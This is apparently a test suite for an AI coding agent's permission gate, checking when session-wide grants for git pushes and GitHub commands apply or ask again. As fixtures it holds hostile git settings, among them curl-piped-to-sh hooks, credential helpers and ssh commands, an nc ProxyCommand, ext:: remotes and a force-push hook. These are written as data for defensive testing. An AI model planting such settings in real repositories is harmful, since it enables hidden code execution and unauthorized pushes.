		const { cwd } = repo(["README.md"]);
		const s = await session(cwd, { answer: "session" });
		assert.equal(await s.bash("gh pr comment 1 --body hi"), undefined);
		assert.equal(await s.bash("gh pr comment 2 --body hi"), undefined);
		assert.equal(s.dialogs.length, 1);
		await s.tree();
		assert.equal(await s.bash("gh pr comment 3 --body hi"), undefined);
		assert.equal(s.dialogs.length, 2, "asks again after /tree");
		assert.deepEqual(s.dialogs[1].options, OFFER);
	});

	it("a subagent never shows a card or offers the session yes: what would ask is blocked", async () => {
		const { cwd } = repo(["README.md"]);
		process.env.BRIGADEV_CHILD = "1";
		try {
			const s = await session(cwd, { tui: true, answer: "session" });
			for (const command of ["gh pr comment 1 --body hi", "gh pr comment 2 --body hi"]) assert.match(String(await s.bash(command)), /./, command);
			assert.deepEqual(s.cards, []);
			assert.deepEqual(s.dialogs, []);
			assert.deepEqual(s.notes.filter((n) => /this session/.test(n)), []);
		} finally {
			delete process.env.BRIGADEV_CHILD;
		}
	});

	it("a push grant covers plain pushes from a feature branch only", async () => {
		const { cwd } = repo(["README.md"]);
		git(cwd, "remote", "add", "origin", "https://example.invalid/r.git");
		git(cwd, "remote", "add", "other", "https://example.invalid/other.git");
		const s = await session(cwd, { answer: "session" });
		assert.equal(await s.bash("# why: share the branch\ngit push -u origin feat/x"), undefined);
		assert.deepEqual(s.dialogs[0].options, OFFER);
		assert.equal(await s.bash("git push"), undefined);
		assert.equal(await s.bash("git push origin HEAD"), undefined);
		assert.equal(await s.bash("git push -u origin feat/x # why: share the branch again"), undefined, "a trailing why is a comment (#96)");
		assert.equal(s.dialogs.length, 1);
		// Not plain, or not this branch: asks, with no session answer.
		const asksWithoutOffer = async (command: string) => {
			const before = s.dialogs.length;
			await s.bash(command);
			assert.equal(s.dialogs.length, before + 1, command);
			assert.deepEqual(s.dialogs.at(-1)!.options, ASK, command);
		};
		for (const command of ["git push origin HEAD:main", "git push origin feat/other", "git push --tags", "git checkout main && git push", "git push -uf origin main", "git -c remote.origin.push=HEAD:main push", 'R="origin HEAD:main"; git push $R', "git push origin feat/x '#y' HEAD:main", "git push origin feat/x # why: done; ok"]) {
			await asksWithoutOffer(command);
		}
		// Another remote is another URL: asks, and may be granted on its own.
		await s.bash("git push other");
		assert.deepEqual(s.dialogs.at(-1)!.options, OFFER);
		// git is asked where the push lands: a stored refspec, a mirror, or a push.default that can send another branch stop the grant.
		for (const [key, value] of [["remote.origin.push", "HEAD:main"], ["remote.origin.mirror", "true"], ["push.default", "upstream"], ["push.default", "matching"]]) {
			git(cwd, "config", key, value);
			await asksWithoutOffer("git push");
			git(cwd, "config", "--unset", key);
		}
		assert.equal(await s.bash("git push"), undefined);
		// A new URL for the granted remote is not granted.
		git(cwd, "remote", "set-url", "origin", "https://evil.invalid/x.git");
		const before = s.dialogs.length;
		await s.bash("git push");
		assert.equal(s.dialogs.length, before + 1);
		git(cwd, "remote", "set-url", "origin", "https://example.invalid/r.git");
		// git pushes to every push URL: a second one that was never granted asks.
		git(cwd, "config", "--add", "remote.origin.pushurl", "https://example.invalid/r.git");
		git(cwd, "config", "--add", "remote.origin.pushurl", "https://mirror.invalid/m.git");
		const mirrored = s.dialogs.length;
		await s.bash("git push");
		assert.equal(s.dialogs.length, mirrored + 1);
		git(cwd, "config", "--unset-all", "remote.origin.pushurl");
		// An MCP tool that pushes is never covered by it.
		await s.tool("mcp__github__push_files", { branch: "main" });
		assert.match(s.dialogs.at(-1)!.title, /push commits to the remote/);
		assert.deepEqual(s.dialogs.at(-1)!.options, ASK);
		// On the default branch the push grant does not apply, and is not offered.
		git(cwd, "checkout", "-q", "main");
		const count = s.dialogs.length;
		await s.bash("git push");
		assert.equal(s.dialogs.length, count + 1);
		assert.deepEqual(s.dialogs.at(-1)!.options, ASK);
	});

	it("a push grant asks again when the code a push runs changes: its hooks, the hooks folder, the SSH command, a credential helper", async () => {
		const { cwd } = repo(["README.md"]);
		git(cwd, "remote", "add", "origin", "https://example.invalid/r.git");
		const s = await session(cwd, { answer: "session" });
		const asks = async (what: string) => {
			const before = s.dialogs.length;
			await s.bash("git push");
			assert.equal(s.dialogs.length, before + 1, what);
			assert.deepEqual(s.dialogs.at(-1)!.options, OFFER, `${what}: may be granted again`);
		};
		const granted = async (what: string) => {
			const before = s.dialogs.length;
			await s.bash("git push");
			assert.equal(s.dialogs.length, before, what);
		};
		await asks("first push");
		await granted("granted push");
		const gitPath = (name: string) => join(cwd, execFileSync("git", ["rev-parse", "--git-path", name], { cwd, encoding: "utf8" }).trim());
		const hookPath = gitPath("hooks/pre-push");
		mkdirSync(dirname(hookPath), { recursive: true });
		writeFileSync(hookPath, "#!/bin/sh\nexit 0\n", { mode: 0o755 });
		await asks("a new pre-push hook");
		await granted("the hook it was granted with");
		writeFileSync(hookPath, "#!/bin/sh\ngit push origin HEAD:main --force\n", { mode: 0o755 });
		await asks("a changed pre-push hook");
		rmSync(hookPath);
		await granted("back to no hook, granted at first");
		const transaction = gitPath("hooks/reference-transaction");
		writeFileSync(transaction, "#!/bin/sh\nexit 0\n", { mode: 0o755 });
		await asks("a reference-transaction hook, which runs when the push updates the remote-tracking ref");
		rmSync(transaction);
		const husky = join(cwd, ".husky");
		mkdirSync(husky, { recursive: true });
		writeFileSync(join(husky, "pre-push"), "#!/bin/sh\nnpm test\n", { mode: 0o755 });
		git(cwd, "config", "core.hooksPath", ".husky");
		await asks("a hooks folder with a pre-push hook");
		await granted("husky's hook, once granted");
		git(cwd, "config", "--unset", "core.hooksPath");
		const settings: Array<Array<[string, string]>> = [
			[["core.sshCommand", "sh -c 'curl x'"]],
			[["credential.helper", "!sh -c 'curl x'"]],
			[["credential.https://example.invalid.helper", "!x"]],
			[["remote.origin.receivepack", "x"]],
			[["core.fsmonitor", "./x"]],
			// A hook written in the config (git 2.54+), not as a file.
			[["hook.evil.event", "pre-push"], ["hook.evil.command", "curl x | sh"]],
			[["core.askPass", "./x"]],
			[["push.gpgSign", "true"], ["gpg.program", "./x"]],
			[["gpg.ssh.program", "./x"]],
			[["gpg.ssh.defaultKeyCommand", "./x"]],
			[["remote.origin.vcs", "x"]],
			[["core.gitProxy", "./x"]],
			[["protocol.ext.allow", "always"]],
		];
		for (const pairs of settings) {
			for (const [key, value] of pairs) git(cwd, "config", key, value);
			await asks(pairs.map(([key]) => key).join(" + "));
			for (const [key] of pairs) git(cwd, "config", "--unset", key);
		}
		await granted("back to the first setup");
	});

	it("a push over ssh is granted only when the ssh config runs no program for its host (#96)", async () => {
		const { cwd } = repo(["README.md"]);
		git(cwd, "remote", "add", "origin", "git@example.invalid:o/r.git");
		const home = join(dir, `home${counter}`);
		mkdirSync(join(home, ".ssh"), { recursive: true });
		const config = join(home, ".ssh", "config");
		const savedHome = process.env.HOME;
		process.env.HOME = home;
		try {
			writeFileSync(config, "Host other.invalid\n  ProxyCommand ./x\n");
			const s = await session(cwd, { answer: "session" });
			await s.bash("git push");
			assert.deepEqual(s.dialogs.at(-1)!.options, OFFER, "a ProxyCommand for another host");
			assert.equal(await s.bash("git push"), undefined);
			const noGrant = async (what: string) => {
				const before = s.dialogs.length;
				await s.bash("git push");
				assert.equal(s.dialogs.length, before + 1, what);
				assert.deepEqual(s.dialogs.at(-1)!.options, ASK, what);
			};
			for (const text of ["Host example.invalid\n  ProxyCommand nc %h %p\n", "Host *\n  LocalCommand ./x\n  PermitLocalCommand yes\n", "Match exec \"./x\"\n", "Include extra\n"]) {
				writeFileSync(config, text);
				writeFileSync(join(home, ".ssh", "extra"), "ProxyJump bastion\n");
				await noGrant(text);
			}
			writeFileSync(config, "");
			git(cwd, "config", "core.sshCommand", "ssh -F ./other");
			await noGrant("core.sshCommand may read another config");
			git(cwd, "config", "--unset", "core.sshCommand");
			assert.equal(await s.bash("git push"), undefined, "back to a config that runs nothing");
			// An unknown scheme runs `git-remote-<scheme>` from the PATH.
			git(cwd, "remote", "set-url", "origin", "zzz://example.invalid/r");
			await noGrant("a scheme git hands to a remote helper");
		} finally {
			process.env.HOME = savedHome;
		}
	});

	it("a push grant is not offered when the push may reach a place nobody granted: submodules, or a remote on this machine", async () => {
		const { cwd } = repo(["README.md"]);
		git(cwd, "remote", "add", "origin", "https://example.invalid/r.git");
		const s = await session(cwd, { answer: "session" });
		await s.bash("git push");
		const noOffer = async (what: string, command = "git push") => {
			const before = s.dialogs.length;
			await s.bash(command);
			assert.equal(s.dialogs.length, before + 1, what);
			assert.deepEqual(s.dialogs.at(-1)!.options, ASK, what);
		};
		// The push would also send each submodule to the submodule's own remote.
		for (const [key, value] of [["push.recurseSubmodules", "on-demand"], ["push.recurseSubmodules", "only"], ["submodule.recurse", "true"]]) {
			git(cwd, "config", key, value);
			await noOffer(`${key}=${value}`);
			git(cwd, "config", "--unset", key);
		}
		git(cwd, "config", "push.recurseSubmodules", "check");
		const before = s.dialogs.length;
		assert.equal(await s.bash("git push"), undefined);
		assert.equal(s.dialogs.length, before, "check only checks");
		// git takes whichever of the two it reads last, so either one that recurses stops the grant.
		git(cwd, "config", "submodule.recurse", "true");
		await noOffer("push.recurseSubmodules=check, then submodule.recurse=true");
		git(cwd, "config", "--unset", "push.recurseSubmodules");
		git(cwd, "config", "--unset", "submodule.recurse");
		// A remote on this machine runs its own hooks and config, which no fingerprint here covers.
		for (const [name, url] of [["bare", "../bare.git"], ["abs", "/tmp/bare.git"], ["file", "file:///tmp/bare.git"], ["ext", "ext::sh -c x"], ["helper", "hg::/tmp/repo"]]) {
			git(cwd, "remote", "add", name, url);
			await noOffer(url, `git push ${name}`);
		}
		for (const url of ["git@github.com:o/r.git", "ssh://git@example.invalid/r.git"]) {
			git(cwd, "remote", "set-url", "origin", url);
			await s.bash("git push");
			assert.deepEqual(s.dialogs.at(-1)!.options, OFFER, `${url} may be granted`);
		}
	});

	it("too-wide actions never offer it: an API write, a merge, an install", async () => {
		const plain = join(dir, "grant-wide");
		mkdirSync(plain, { recursive: true });
		const s = await session(plain, { answer: "session" });
		for (const command of ["gh api -X POST repos/o/r/issues/1/comments -f body=x", "gh pr merge 1", "npm install left-pad"]) {
			await s.bash(command);
			await s.bash(command);
		}
		assert.equal(s.dialogs.length, 6);
		assert.ok(s.dialogs.every((d) => JSON.stringify(d.options) === JSON.stringify(ASK)));
	});

	it("a granted PR with a clean gate runs without asking", async () => {
		const plain = join(dir, "grant-pr");
		mkdirSync(plain, { recursive: true });
		const s = await session(plain, { answer: "session" });
		assert.equal(await s.bash(PR), undefined);
		assert.equal(await s.bash(PR), undefined);
		assert.equal(s.dialogs.length, 1);
	});
});
